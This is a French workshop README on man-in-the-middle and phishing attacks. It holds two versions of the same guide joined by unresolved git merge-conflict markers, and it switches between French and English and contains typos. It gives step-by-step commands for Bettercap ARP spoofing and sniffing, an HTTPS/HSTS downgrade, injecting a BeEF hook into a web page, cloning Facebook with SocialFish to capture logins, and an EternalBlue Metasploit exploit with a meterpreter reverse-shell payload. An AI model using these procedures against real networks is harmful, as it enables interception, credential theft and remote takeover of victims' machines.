<<<<<<< HEAD

# 🌐 Man-In-The-Middle Attacks & Tools (Cybersecurity Workshop)

Bienvenue dans ce guide structuré et visuel sur les attaques de type *Man In The Middle* (MITM). Ce document est basé sur un atelier d’initiation à l’éthique du hacking et aux outils réseau tels que **Bettercap**, **BeEF**, **SocialFish**, **Zenmap**, et **Metasploit**.

---

## 🎥 Vidéo de Démonstration
👉 [Regarder sur Facebook](https://www.404.com)

---

## 📁 Fichiers d'installation

- 🔗 [Fichiers Google Drive](https://drive.google.com/open?id=1t2LhMz6TcZ1ne5fXdH1WG3NwOr57WIb_)
- 💿 Kali Linux: [Télécharger l’image](https://images.offensive-security.com/virtual-images/kali-linux-2019.4-vbox-amd64.ova)
- 💻 Windows 7 ISO: [Télécharger](https://softlay.net/operating-system/windows-7-ultimate-iso-download.html)

---

## ⚙️ Bettercap

**Bettercap** est un framework puissant écrit en Go. Voici les étapes :

```bash
apt install bettercap
apt-get update
bettercap
help
net.probe on
net.show
set arp.spoof.fullduplex true
set arp.spoof.targets 192.168.1.X
arp.spoof on
net.sniff on
```

Ouvrir Wireshark pour capturer les paquets :

```bash
wireshark
```

Pour détourner HTTPS :
```bash
rm /usr/share/bettercap/caplets/hstshijack
git clone https://github.com/The-Assembly/Intro-to-Ethical-Hacking/blob/master/hstshijack/
cp hstshijack /usr/share/bettercap/caplets/
hstshijack/hstshijack
```

---

## 🎯 BeEF

```bash
apt-get update
apt install beef.xss
beef-xss
# Notez le mot de passe pour plus tard
```

Ajoutez le script hook dans `/var/www/html/index.html`, lancez Apache :
```bash
apt install apache2
service apache2 start
```

Accès via navigateur : `http://<votre-ip>`

---

## 🎭 SocialFish

```bash
git clone https://github.com/UndeadSec/SocialFish
cd SocialFish/
apt-get install python3 python3-pip python3-dev -y
pip3 install -r requirements.txt
python3 SocialFish.py root pass
```

Utilisation via navigateur sur `http://0.0.0.0:5000/neptune`

---

## 🌐 Zenmap

1. Lancez Zenmap
2. Obtenez la gateway : `route -n`
3. Scanner : `Quick Scan Plus`
4. Identifiez les IPs et ciblez Windows 7

---

## 💣 Metasploit

```bash
git clone https://github.com/ElevenPaths/Eternalblue-Doublepulsar-Metasploit
cp <exploit>.rb /usr/share/Metasploit-framework/modules/exploits/windows/smb/
msfconsole
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS <ip_victime>
run
use exploit/windows/smb/eternalblue_doublepulsar
set PROCESSINJECT lssas.exe
set PAYLOAD windows/x64/meterpeter/reverse_tcp
set LHOST <votre-ip>
run
```

---

## 🧠 Avertissement

> **Ce guide est à but éducatif uniquement. L’utilisation malveillante de ces outils est illégale.**

---

## ✨ Auteur

Made with ❤️ by the Cybersecurity Learning Group.
=======
# Introduction au Hacking Éthique et à la Cyber-sécurité

Ceci est un tutoriel d'atelier pour débutants sur les outils de `network hacking` tels que **BeEF**, **Social Fish** et **Bettercap**.

## Fichiers d'installation
Copiez le lien entier, au lieu de cliquer sur l'hyperlien.

https://drive.google.com/open?id=1t2LhMz6TcZ1ne5fXdH1WG3NwOr57WI_
<br/>

**Image Kali Linux**: https://images.offensive-security.com/virtual-images/kali-linux-2019.4-vbox-amd64.ova <br/>
**Instructions d'installation pour Windows**: https://www.youtube.com/watch?v=XlJ7FsI0wj4 <br/>
**Instructions d'installation pour Mac**: https://www.youtube.com/watch?v=J7VFSrye8u0 <br/>
<br/>
**Image Windows 7** -https://softlay.net/operating-system/windows-7-ultimate-iso-download.html <br/>
**Instructions d'installation pour Windows**: https://www.youtube.com/watch?v=cpRTGtCmZUs <br/>
**Instructions d'installation pour Mac**:https://www.youtube.com/watch?v=HAKJdqYEEmY <br/>

## Bettercap

**Bettercap** est un `framework` puissant, facilement extensible et portable écrit en Go. Il vise à offrir aux `security researchers`, `red teamers` et `reverse engineers` une solution facile à utiliser et tout-en-un avec toutes les fonctionnalités dont ils pourraient avoir besoin pour effectuer des `reconnaissance` et attaquer les `WiFi networks`, les `Bluetooth Low Energy devices`, les `wireless HID devices` et les `Ethernet networks`.

Mettre la machine sous tension

Okay, pour commencer à travailler, nous devons d'abord rechercher et cliquer sur “VirtualBox”, puis sélectionner le moteur et cliquer sur `start` en haut. De cette façon, nous avons tout configuré pour commencer à travailler avec **Kali Linux** avec
`Default username`: `root` et `pass`: `toor`

1.  Cliquez sur le **Terminal**.
2.  Installez **Bettercap**.

```apt install bettercap```

3.  Mettez à jour les dépôts.

```apt-get update```

4.  Tapez “bettercap” et “help” pour afficher toutes les commandes disponibles pour utiliser cet outil.
5.  Pour voir les clients qui sont connectés au même réseau :

```net.probe on```

6.  Pour afficher tous les appareils connectés à votre réseau :

```net.show```

7.  Pour commencer le processus de `spoofing` d'une `IP Address` :

```help arp.spoof```

8.  Maintenant, nous `proxy` la connexion car nous voulons que la victime sache que nous sommes la `gateway`, mais nous ne voulons pas que la `gateway` sache que nous la ciblons afin de pouvoir obtenir des réponses.

```set arp.spoof.fullduplex true```

9.  Pour sélectionner l'`IP address` de la victime que nous voulons cibler, remplissez simplement les espaces “bla” avec des nombres.

```set arp.spoof.targets bla.bla.bla.bla```

10. Pour démarrer l'`spoof attack` :

```arp.spoof on```

11. Pour capturer les `data` de la victime, également appelé “`sniffing`” :

```net.sniff on```

12. Maintenant, nous utilisons **WireShark** qui est un outil qui capture les informations de la victime et les décode dans un fichier facile à lire par l'utilisateur. Pour exécuter le programme, tout ce que vous avez à faire est de taper “wireshark” sur un autre nouveau `terminal`.

13. Maintenant, pour lancer l'attaque sur l'`interface` souhaitée, sélectionnez “`etho`” et observez le `traffic`, choisissez un `site` et arrêtez le `traffic`, puis écrivez “`http`” sur le `filter`.

14. C'est l'heure du `Testing Time` !!! Tout ce que vous avez à faire est d'aller sur n'importe quel site Web “`http`” (et non “`https`”), puis vous pouvez entrer des données et vérifier les `POST Packets` pour voir comment vos `data` ont été `sniffed` et envoyées au `hacker`.

15. Donc, après avoir appris à l'utiliser sur `http`. Nous allons apprendre à `downgrade` n'importe quel site Web tel que “`https`” et “`hsts`” en “`http`”. Nous commençons par aller dans le `directory` ci-dessous et supprimer le fichier nommé “`hstshihack`”.

```/usr/share/bettercap/caplets```

16. Maintenant, nous téléchargeons le nouveau fichier en `cloning` le `github repository` de l'outil “`hstshijack`”.

```git clone [https://github.com/The-Assembly/Intro-to-Ethical-Hacking/blob/master/hstshijack/](https://github.com/The-Assembly/Intro-to-Ethical-Hacking/blob/master/hstshijack/)```

17. Ensuite, nous allons dans le fichier `downloads` et coupons le fichier nommé “`hstshijack`” et le collons à la place du fichier précédent en suivant ce `path` :

```/usr/share/bettercap/caplets```

18. Enfin, pour utiliser l'outil, nous devons taper dans le `terminal` et suivre les étapes ci-dessus à partir du numéro 3 pour effectuer l'attaque.

```hstshijack/hstshijack```

## BeEF

**BeEF** est un outil de `penetration testing` qui se concentre sur les `web browsers vulnerabilities` afin de sécuriser les `web browsers` contre les `malicious attacks`.

1.  Tout d'abord, nous devons `update` les `repositories` pour nous assurer de commencer `fresh` 

```apt-get update```

2.  Nous installons l'outil.

```apt install beef.xss```

3.  Nous initialisons l'outil en tapant “`beef-xss`”.
4.  Il vous sera alors demandé de taper un `password`. Entrez le `password` de votre choix. Cependant, assurez-vous de vous souvenir de ce `password` car vous en aurez besoin plus tard pour une étape suivante.

5.  Recherchez la `script tag` et copiez-la.

6.  Pour effectuer notre `attack`, vous devez `inject` la `code line` dans le site Web en la collant sur le `apache server`. Vous devez donc naviguer dans le `folder` souhaité en allant dans “`home`” et écrire le morceau suivant :

```/var/www/html/index.html```

7.  Collez la `script line` dans le fichier ci-dessus, puis repérez l'`IP Address` en bas du fichier et remplissez votre propre `IP address` de l'appareil.

8.  Allez dans le `browser` et ajoutez un zéro à l'`IP address` en haut, comme “172.0.0.1”. Vous serez alors redirigé vers une `login page`, il suffit d'entrer “beef” comme `username` et le `password` que vous avez défini précédemment.

9.  Maintenant, nous devons lancer le `Apache Server` en tapant les commandes suivantes :

```apt apache2 install```service apache2 start```

10. Ensuite, nous devons `hook` un `server file`. Nous allons donc dans le `browser` et collons l'`IP address` de la victime, qui est dans ce cas notre `IP address` que nous avons obtenue avec la commande `-ipconfig-`. Vous devriez alors être redirigé vers une page avec un message indiquant que vous êtes `hooked`.

11. Next, we should have a connection on some networks under online browsers. So under online browsers, after clicking on the wanted network address, you’ll find a list of commands and ways to play with and execute attacks on the victim such as “Alert Dialogue” option. This will display the directed message on the victim’s device.

12. There are many other commands that could performed such as Pretty theft and Google Phishing which creates a fake page exactly like google to record your activities.

## Social Phishing

C'est un outil utilisé pour créer un `duplicate` d'un `popular site` comme Facebook, Instagram, Twitter, etc., afin que le `hacker` puisse tromper la victime en lui faisant croire que c'est la vraie page et la faire se connecter avec ses `data`, puis être capable de `manipulate` les `data` et peut-être la faire chanter avec.

1.  Pour commencer, nous devons `install` l'outil en `cloning` son `github repository`.

```git clone https://github.com/UndeadSec/SocialFish```

2.  Nous naviguons vers le `folder` que nous venons de `clone` en tapant “`dir`” puis :

```cd SocialFish/```

3.  Parce que cet outil est `python scripted`, nous devrons appliquer les commandes suivantes :

```apt-get install python3 python3-pip python3-dev -y```python -m pip install -r requirements.txt```

4.  Maintenant, nous initialisons le `service` :

```python3 SocialFish.py root pass```

5.  Ensuite, vous allez en haut sous le `logo Social Fish`, vous remarquerez une ligne qui dit :
    “Go to **http://0.0.0.0:5000/neptune** to start”. Vous collez donc l'`IP address` dans votre `browser`.

6.  Vous serez redirigé vers une `login page` où vous pouvez entrer “root” pour l'`username` et “pass” pour le `password`.

7.  Maintenant, vous pouvez écrire le nom du `website` que vous souhaitez `clone` et celui vers lequel être redirigé. Par exemple:

8.  Maintenant, si vous copiez l'`IP address` “0.0.0.0:5000/Neptune”, vous serez redirigé vers la page `cloned` qui est dans ce cas Facebook. C'est une fausse page basée sur le `design` de Facebook et tout ce que vous entrez est copié et envoyé au `hacker`. Pour le tester, entrez simplement n'importe quel texte `garbage` et soumettez-le.

9.  Vous pouvez vérifier vos `entries` ou les `responses` obtenues à partir du `fake site` que nous avons `cloned` en descendant sur la page originale et en cliquant sur “View” pour voir quels `username` et `pass` ont été entrés.

### Zenmap

**Zenmap** est l'`Nmap security scanner graphical user interface` et offre des centaines d'options. Il permet aux utilisateurs de faire des choses comme `save scans` et de les comparer, de visualiser des `network topology maps`, d'afficher des `ports running` sur un `host` ou tous les `hosts` sur un réseau, et de stocker des `scans` dans une `searchable database`.

1.  Cliquez sur l'`Zenmap icon` dans le panneau de gauche sur le `desktop Linux`.
2.  Allez dans le `terminal` pour obtenir la `gateway` :

```gateway route -n```

3.  Ensuite, nous allons dans l'onglet `target` et entrons la `gateway` trouvée avec `/24`.
4.  Ensuite, nous choisissons “`Quick Scan plus`” comme `profile`.
5.  Après avoir attendu un certain temps, nous pourrons voir toutes les `IP addresses` qui sont connectées sur cette `gateway`.
6.  Nous en choisissons une comme notre `target`. Dans ce cas, nous en choisirons une avec **Windows 7**.
7.  Maintenant, nous ne savons pas si ce réseau est `vulnerable` ou non. Pour cela, nous utiliserons un outil appelé “**Metasploit**” qui sera discuté plus en détail à l'étape suivante.

### Metasploit

Le **Metasploit Framework** est une `open source penetration testing and development platform` qui fournit des `exploits` pour une variété d'`applications`, d'`operating systems` et de `platforms`. **Metasploit** est l'un des outils de `penetration testing` les plus couramment utilisés et est intégré à **Kali Linux**.

1.  Nous commençons par `cloning` le `github repository` de l'outil **Metasploit**.

```git clone [https://github.com/ElevenPaths/Eternalblue-Doublepulsar-Metasploit](https://github.com/ElevenPaths/Eternalblue-Doublepulsar-Metasploit)```

2.  Ensuite, nous allons dans le `root directory` et choisissons le fichier avec l'`extension .rb`. Nous le copions, puis suivons ce `path` :

```/usr/share/Metasploit-framework/modules/exploits/windows/smb```

3.  We paste the file copied before inside the `smb folder`.
4.  Then, we go back to the `terminal` so that we can run the `attack`. We do that by first typing

```msfconsole```

5.  Now, to check whether the device is `vulnerable` or not we go to `terminal` and say

```use auxiliary/scanner/smb/smb_ms17_010```

6.  Now we `show options` to see the different things we could do with the tool.
7.  Then, we would want to `set` the `target IP` which in this case will be our own device `IP`. This could be found by typing “`ifconfig`” on **Linux** or “`ipconfig`” on the device `cmd` and then we type this without the “`<<>>`”

```set RHOSTS <<victim’s ip add>>```

8.  Now we `run` the `attack` by simply typing “`run`”.
9.  Then you’ll see how it would tell you whether this network is `vulnerable` or not so since ours is we will do this

```use exploit/windows/smb/eternalblue_doublepulsar```

10. Now, we will try `gaining access` to the `target` again by

```set RHOSTS <<victim’s ip add>>```

11. Then to target a fast and basic `process` that runs on every device to `inject` the `attack` on

```set PROCESSINJECT lssas.exe```set PAYLOAD windows/x64/meterpeter/reverse_tcp```

12. Now, we `set` the `Local host` of which is the hacker’s `ip address` as it is used to access the `network services` running on his `host`.

```set LHOST <<your ip address>>```

13. Last we `run` the `attack` by typing “`run`” followed by “`help`” and then we follow the presenter to see all different `techniques` that could be used with this tool.

**UwU**
>>>>>>> 475410a (updateing)
